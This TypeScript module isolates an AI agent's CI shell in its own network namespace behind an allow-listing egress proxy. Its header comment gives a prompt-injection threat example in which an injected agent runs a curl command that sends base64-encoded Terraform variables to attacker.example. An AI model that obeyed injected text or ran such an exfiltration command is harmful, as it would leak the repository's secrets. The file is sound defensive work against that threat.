/**
 * Network policy for the agent's sandboxed shell (SEC-06).
 *
 * THE PROBLEM. Anything the agent can read it can send: a prompt-injected agent
 * that has read `variables.tf` runs `curl https://attacker.example/?d=<base64>`.
 * The sandbox's mount and PID namespaces do not touch the network.
 *
 * THE POLICY. In CI the shell (and the lifecycle hooks, which run in the same
 * sandbox) is started in its OWN network namespace, which has no interface but
 * a loopback. The one route out is a CONNECT proxy the engine runs outside the
 * sandbox (`shellEgressProxy.ts`) that tunnels only to allow-listed hostnames.
 * Inside the namespace a tiny relay turns a loopback TCP port into a connection
 * to that proxy's unix socket, and `HTTPS_PROXY` points the tools at it. A
 * filesystem socket is how the proxy crosses the namespace boundary, because it
 * does not depend on a veth pair, routing or root-owned firewall state.
 *
 * ONE SOCKET PER COMMAND. A unix socket crosses network namespaces, and every proxy of the
 * run (the shell's, and the narrower ones some commands are given) listens in one
 * directory as the same user the commands run as. So the directory is never visible to a
 * command: inside its mount namespace the launcher binds the ONE socket the command is
 * entitled to onto a fixed mountpoint outside the directory ({@link egressBoundSocketPath})
 * and covers the whole directory with an empty tmpfs, and the relay connects to the
 * mountpoint. A command that has no route gets the cover and no socket. A proxy started
 * after a command did is in a directory that command no longer sees.
 *
 * The allow-list is the defaults below plus `shell_network_allow` from
 * `.arkwarden.yml` (and, for the two withheld hosts `github.com` and `pypi.org`, the workflow's
 * `shell_network_restore` input, which a file cannot supply); on a pull request that key is read from the BASE ref (see
 * `baseRefConfig.ts`), so a PR cannot allow-list the host it wants to send to.
 *
 * FAIL CLOSED. When the runner cannot give the shell its own network namespace
 * the shell refuses to run, unless the repo sets `shell_network: open`, which is
 * the one explicit opt-out and runs the shell with the host network.
 */
import { closeSync, fstatSync, lstatSync, mkdtempSync, openSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CONFIG_FILE } from "#app/brand";
import {
  displayHost,
  type EgressProxy,
  type RefusalReason,
  type RefusedHost,
  startEgressProxy,
} from "#app/mcp/shellEgressProxy";
import {
  defaultShellNetworkPolicy,
  type ShellNetworkPolicy,
  WITHHELD_SHELL_NETWORK_HOSTS,
} from "#app/mcp/shellNetworkPolicy";
import { readTempDir } from "#app/utils/env";
import { log } from "#app/utils/log";
import { tableCell } from "#app/utils/markdownTable";

let policy: ShellNetworkPolicy = defaultShellNetworkPolicy();
let announced = false;

/** set the policy for this run. Called once, when the payload is resolved. */
export function configureShellNetwork(next: ShellNetworkPolicy): void {
  policy = { mode: next.mode, hosts: [...next.hosts], extra: [...(next.extra ?? [])] };
  announced = false;
}

export function shellNetworkPolicy(): ShellNetworkPolicy {
  return policy;
}

// ─── inside the namespace ───────────────────────────────────────────────────

/** the loopback port the relay listens on inside a shell's own namespace. Each namespace has its own, so it cannot collide. */
export const SANDBOX_PROXY_PORT = 3128;

/**
 * The relay: a loopback TCP port in the namespace piped to the proxy's unix
 * socket. Plain JS run with the engine's own node (`node -e`); argv is the port
 * and the socket path. It forwards bytes and decides nothing.
 */
export const RELAY_SOURCE =
  'const net=require("node:net");const[port,sock]=process.argv.slice(1);' +
  "net.createServer((c)=>{const u=net.connect(sock);const d=()=>{c.destroy();u.destroy()};" +
  'c.on("error",d);u.on("error",d);c.on("close",d);u.on("close",d);c.pipe(u);u.pipe(c)})' +
  '.listen(Number(port),"127.0.0.1");';

/** the exit status the namespace startup uses when the relay never came up. */
const NETNS_STARTUP_FAILED = 97;

function quote(s: string): string {
  return `'${s.replace(/'/g, "'\\''")}'`;
}

/**
 * Bash that runs inside the new namespace, before the user's command: bring the
 * loopback up, start the relay (as the unprivileged user when `dropArgs` are
 * given, so a root process never runs a binary the user can write), and wait
 * until it accepts a connection. A relay that does not come up exits the shell
 * with {@link NETNS_STARTUP_FAILED} rather than leaving a shell with no network
 * and no explanation.
 */
export function netnsStartupScript(opts: {
  socketPath: string;
  nodePath: string;
  dropArgs?: readonly string[];
}): string {
  const drop = opts.dropArgs ? `setpriv ${opts.dropArgs.join(" ")} ` : "";
  return [
    "ip link set lo up 2>/dev/null || ifconfig lo up 2>/dev/null;",
    `${drop}${quote(opts.nodePath)} -e ${quote(RELAY_SOURCE)} ${SANDBOX_PROXY_PORT} ${quote(opts.socketPath)} >/dev/null 2>&1 &`,
    "ready=0;",
    `for _ in {1..50}; do if (exec 3<>/dev/tcp/127.0.0.1/${SANDBOX_PROXY_PORT}) 2>/dev/null; then ready=1; break; fi; sleep 0.1; done;`,
    `[ "$ready" = 1 ] || { echo "arkwarden: the shell's network relay did not start" >&2; exit ${NETNS_STARTUP_FAILED}; };`,
  ].join(" ");
}

/** the proxy variables the shell's tools read, pointed at the relay. */
export function shellProxyEnv(): Record<string, string> {
  const url = `http://127.0.0.1:${SANDBOX_PROXY_PORT}`;
  const noProxy = "localhost,127.0.0.1,::1";
  return {
    HTTP_PROXY: url,
    HTTPS_PROXY: url,
    http_proxy: url,
    https_proxy: url,
    NO_PROXY: noProxy,
    no_proxy: noProxy,
    // node 24+ fetch ignores the variables above unless asked.
    NODE_USE_ENV_PROXY: "1",
  };
}

// ─── outside the namespace: the proxy ───────────────────────────────────────

let proxy: Promise<EgressProxy> | undefined;
let started: EgressProxy | undefined;
let proxyDir: string | undefined;
let boundSocket: string | undefined;
let boundIdentity: string | undefined;
/** the file each proxy socket was when the run started it, by path (see {@link recordEgressSocket}). */
const socketIdentities = new Map<string, EgressFile>();
/** the mountpoint, held open for the run so its inode cannot be freed and handed to another file. */
let boundFd: number | undefined;
const scoped = new Map<string, Promise<EgressProxy>>();
const scopedStarted = new Map<string, EgressProxy>();
let unavailable: string | undefined;

/** a short, owner-only directory for the socket; unix socket paths top out near 108 bytes. */
function socketDir(): string {
  const base = readTempDir() ?? tmpdir();
  const dir = mkdtempSync(join(base, "egress-"));
  if (join(dir, "proxy.sock").length <= 100) return dir;
  rmSync(dir, { recursive: true, force: true });
  return mkdtempSync(join(tmpdir(), "iw-egress-"));
}

/** a file the run made: `device:inode` (as `stat -c %d:%i` prints it) and whether it is a socket. */
export interface EgressFile {
  identity: string;
  socket: boolean;
}

/**
 * `device:inode`. An inode number alone is not an identity if a freed one can be handed to the
 * next file made, so each file named is kept from being freed for the run: the mountpoint by
 * a descriptor the engine holds open (see {@link makeMountpoint}), each proxy socket by the
 * proxy listening on it (a bound unix socket pins its inode even once the path is unlinked).
 * The launcher also requires the type the engine saw. No timestamp is part of it: the engine's
 * own user can change them on files it owns, and a runner's `stat` may not print them the way
 * Node reads them.
 */
function identityOf(st: { dev: bigint; ino: bigint }): string {
  return `${st.dev}:${st.ino}`;
}

/**
 * Make the empty file the launcher binds a socket onto. Made exclusively (`wx`: it never opens
 * a file, or follows a link, that is already there), and a path someone else got to first is
 * removed and made again, so the file a command later finds is the one the run made.
 */
function makeMountpoint(path: string): string {
  for (let attempt = 0; ; attempt++) {
    try {
      // the descriptor stays open for the run (close-on-exec, so no child has it): a file that
      // is unlinked while a descriptor is open keeps its inode number, so no other file gets it
      const fd = openSync(path, "wx", 0o600);
      try {
        const identity = identityOf(fstatSync(fd, { bigint: true }));
        boundFd = fd;
        return identity;
      } catch (err) {
        closeSync(fd);
        throw err;
      }
    } catch (err) {
      if ((err as NodeJS.ErrnoException).code !== "EEXIST" || attempt > 0) throw err;
      rmSync(path, { force: true });
    }
  }
}

/**
 * The directory the proxies' sockets live in, made on first ask and kept for the run. Every
 * sandboxed command gets it covered with an empty filesystem (see
 * {@link egressBoundSocketPath} for how the one proxy it may use stays reachable): a unix
 * socket crosses network namespaces, so each proxy would otherwise be a way out for every
 * command, whatever hosts that command was meant to reach. Made before any sandboxed
 * command starts, whether or not a proxy ever does, so every command can be given the cover
 * and none can find a socket when it appears later.
 */
export function egressSocketDir(): string {
  if (proxyDir !== undefined) return proxyDir;
  const dir = socketDir();
  proxyDir = dir;
  // an empty file for the launcher to bind a socket onto, next to the directory (not in
  // it: the directory is covered). Made here so it exists before any command starts.
  const bound = `${dir}-bound`;
  boundIdentity = makeMountpoint(bound);
  boundSocket = bound;
  process.once("exit", () => {
    try {
      rmSync(dir, { recursive: true, force: true });
      rmSync(bound, { force: true });
    } catch {
      // best effort: the temp dir cleanup at the run's end covers it as well.
    }
  });
  return dir;
}

/**
 * Where a sandboxed command finds its proxy: a file outside {@link egressSocketDir}, that
 * the launcher binds the command's own proxy socket onto inside the command's mount
 * namespace. The relay connects here, and nothing else in the run's socket directory is
 * visible to the command.
 */
export function egressBoundSocketPath(): string {
  egressSocketDir();
  return boundSocket ?? "";
}

/**
 * The file the mountpoint is, as the run made it (`device:inode`). The launcher opens the
 * mountpoint as root and binds onto that handle only if it is this very file, so one swapped
 * in by another process of the engine's user, whatever it is, is refused rather than trusted.
 */
export function egressBoundIdentity(): string {
  egressSocketDir();
  return boundIdentity ?? "";
}

/**
 * Remember which file the proxy socket at `path` is, now that the engine has made it. The
 * launcher checks the socket it binds against this, so a path another process of the engine's
 * user swapped for a link, or for another proxy's socket, is never bound. Returns the identity.
 */
export function recordEgressSocket(path: string): string {
  const st = lstatSync(path, { bigint: true });
  const file = { identity: identityOf(st), socket: st.isSocket() };
  socketIdentities.set(path, file);
  return file.identity;
}

/** the identity {@link recordEgressSocket} noted for `path`, if the run made that socket. */
export function egressSocketIdentity(path: string): EgressFile | undefined {
  return socketIdentities.get(path);
}

/** one proxy's refusals, logged once per host and reason: a retrying installer would otherwise fill the log. */
function refusalLogger(): (verdict: { host: string; reason: RefusalReason }) => void {
  const refusedOnce = new Set<string>();
  return (verdict) => {
    const key = `${verdict.host}\u0000${verdict.reason}`;
    if (refusedOnce.has(key)) return;
    refusedOnce.add(key);
    log.warning(
      `» shell network: refused ${displayHost(verdict.host)} (${verdict.reason}). ${
        WITHHELD_SHELL_NETWORK_HOSTS.includes(verdict.host)
          ? "If the run needs it, the workflow sets the shell_network_restore input (it cannot come from a file in the checkout)"
          : `If the run needs it, add the host under shell_network_allow in ${CONFIG_FILE} on the base branch`
      }`,
    );
  };
}

/** Start the proxy once for the run (idempotent) and return it. */
export function ensureEgressProxy(): Promise<EgressProxy> {
  proxy ??= (async () => {
    const dir = egressSocketDir();
    const hosts = policy.hosts;
    const instance = await startEgressProxy({
      socketPath: join(dir, "proxy.sock"),
      hosts,
      onRefused: refusalLogger(),
    });
    started = instance;
    recordEgressSocket(instance.socketPath);
    log.info(
      `» shell network: the shell runs in its own network namespace; ${hosts.length} allow-listed hosts, everything else is refused`,
    );
    return instance;
  })();
  return proxy;
}

/** the same hosts, whatever the order: a proxy is shared by the commands that were given the same list. */
function hostsKey(hosts: readonly string[]): string {
  return [...new Set(hosts)].sort().join("\n");
}

/** does `hosts` name what the run's own allow-list does? Then its proxy serves it. */
function isRunPolicy(hosts: readonly string[]): boolean {
  return hostsKey(hosts) === hostsKey(policy.hosts);
}

/**
 * The proxy for a command that gets a narrower allow-list than the shell's (the engine's
 * Terraform: see `terraform/egressHosts.ts`), started once per distinct list. A list equal to
 * the run's own is the run's proxy. Each has its own socket in the covered directory, so the
 * command is given the one that allows exactly its hosts and no other.
 */
export function ensureScopedEgressProxy(hosts: readonly string[]): Promise<EgressProxy> {
  if (isRunPolicy(hosts)) return ensureEgressProxy();
  const key = hostsKey(hosts);
  let pending = scoped.get(key);
  if (!pending) {
    const list = [...new Set(hosts)];
    pending = (async () => {
      const instance = await startEgressProxy({
        socketPath: join(egressSocketDir(), `proxy-${scoped.size}.sock`),
        hosts: list,
        onRefused: refusalLogger(),
      });
      scopedStarted.set(key, instance);
      recordEgressSocket(instance.socketPath);
      log.info(
        `» shell network: a command that runs the tree's own code gets ${list.length} allow-listed hosts (GitHub only where its modules and providers name it)`,
      );
      return instance;
    })();
    scoped.set(key, pending);
  }
  return pending;
}

/** the proxy's socket, when it is up. The sync spawn path needs it already started. */
export function egressSocketPath(hosts?: readonly string[]): string | undefined {
  if (hosts === undefined || isRunPolicy(hosts)) return started?.socketPath;
  return scopedStarted.get(hostsKey(hosts))?.socketPath;
}

/** warn once that the restriction is off, because the repo asked for that. */
export function announceOpenShellNetwork(): void {
  if (announced) return;
  announced = true;
  log.warning(
    `» shell network: ${CONFIG_FILE} sets shell_network: open, so the sandboxed shell has unrestricted network access and anything it can read can be sent out of the run`,
  );
}

/** record why the shell was refused, for the run summary. */
export function noteShellNetworkUnavailable(reason: string): void {
  unavailable = reason;
}

/** test seam: forget the proxy, the policy and every record. */
export async function resetShellNetwork(): Promise<void> {
  const running = [...(started ? [started] : []), ...scopedStarted.values()];
  proxy = undefined;
  started = undefined;
  scoped.clear();
  scopedStarted.clear();
  unavailable = undefined;
  announced = false;
  policy = defaultShellNetworkPolicy();
  await Promise.all(running.map((instance) => instance.close()));
  if (proxyDir) rmSync(proxyDir, { recursive: true, force: true });
  if (boundSocket) rmSync(boundSocket, { force: true });
  proxyDir = undefined;
  boundSocket = undefined;
  boundIdentity = undefined;
  if (boundFd !== undefined) closeSync(boundFd);
  boundFd = undefined;
  socketIdentities.clear();
}

// ─── the run summary ────────────────────────────────────────────────────────

const REASON_TEXT: Record<RefusalReason, string> = {
  "not-allowed": "not on the allow-list",
  "ip-literal": "an IP address",
  "bad-port": "not port 443",
  "bad-target": "not a plain hostname",
  "private-address": "resolves to a non-public address",
  "dns-failed": "did not resolve",
  "plain-http": "plain http",
};

/** the table the summary shows; exported so the shape is testable without a proxy. */
export function renderShellNetworkSummary(
  refused: readonly RefusedHost[],
  note: string | undefined,
): string | undefined {
  const lines: string[] = [];
  if (note) {
    lines.push("### Shell network", "", note);
  }
  if (refused.length > 0) {
    if (lines.length === 0) lines.push("### Shell network", "");
    else lines.push("");
    lines.push(
      "The agent's shell reaches only an allow-list of hosts, and these were refused:",
      "",
      "| Host | Requests | Why |",
      "| --- | ---: | --- |",
    );
    for (const entry of refused.slice(0, 25)) {
      lines.push(
        `| \`${tableCell(entry.host)}\` | ${entry.count} | ${tableCell(REASON_TEXT[entry.reason])} |`,
      );
    }
    if (refused.length > 25) lines.push(`| … | | ${refused.length - 25} more |`);
    lines.push(
      "",
      `To let the shell reach a host, add it to \`shell_network_allow\` in \`${CONFIG_FILE}\` on the base branch: a hostname or \`*.example.com\`, port 443 only. Ports, IP addresses and plain http are never allowed.`,
    );
    if (refused.some((entry) => WITHHELD_SHELL_NETWORK_HOSTS.includes(entry.host))) {
      lines.push(
        "",
        `\`${WITHHELD_SHELL_NETWORK_HOSTS.join("`, `")}\` are withheld because a \`git push\` or a package publish goes there: only the workflow can put one back, with the \`shell_network_restore\` action input, never a file in the checkout.`,
      );
    }
  }
  return lines.length > 0 ? lines.join("\n") : undefined;
}

/** what every proxy of the run refused, a host and reason once with the counts added up. */
function refusedAcrossProxies(): RefusedHost[] {
  const all = new Map<string, RefusedHost>();
  for (const instance of [...(started ? [started] : []), ...scopedStarted.values()]) {
    for (const entry of instance.refused()) {
      const key = `${entry.host}\u0000${entry.reason}`;
      const seen = all.get(key);
      if (seen) seen.count += entry.count;
      else all.set(key, { ...entry });
    }
  }
  return [...all.values()].sort((a, b) => b.count - a.count);
}

/** the run summary's shell-network section, or undefined when there is nothing to say. */
export function shellNetworkSummary(): string | undefined {
  return renderShellNetworkSummary(refusedAcrossProxies(), unavailable);
}
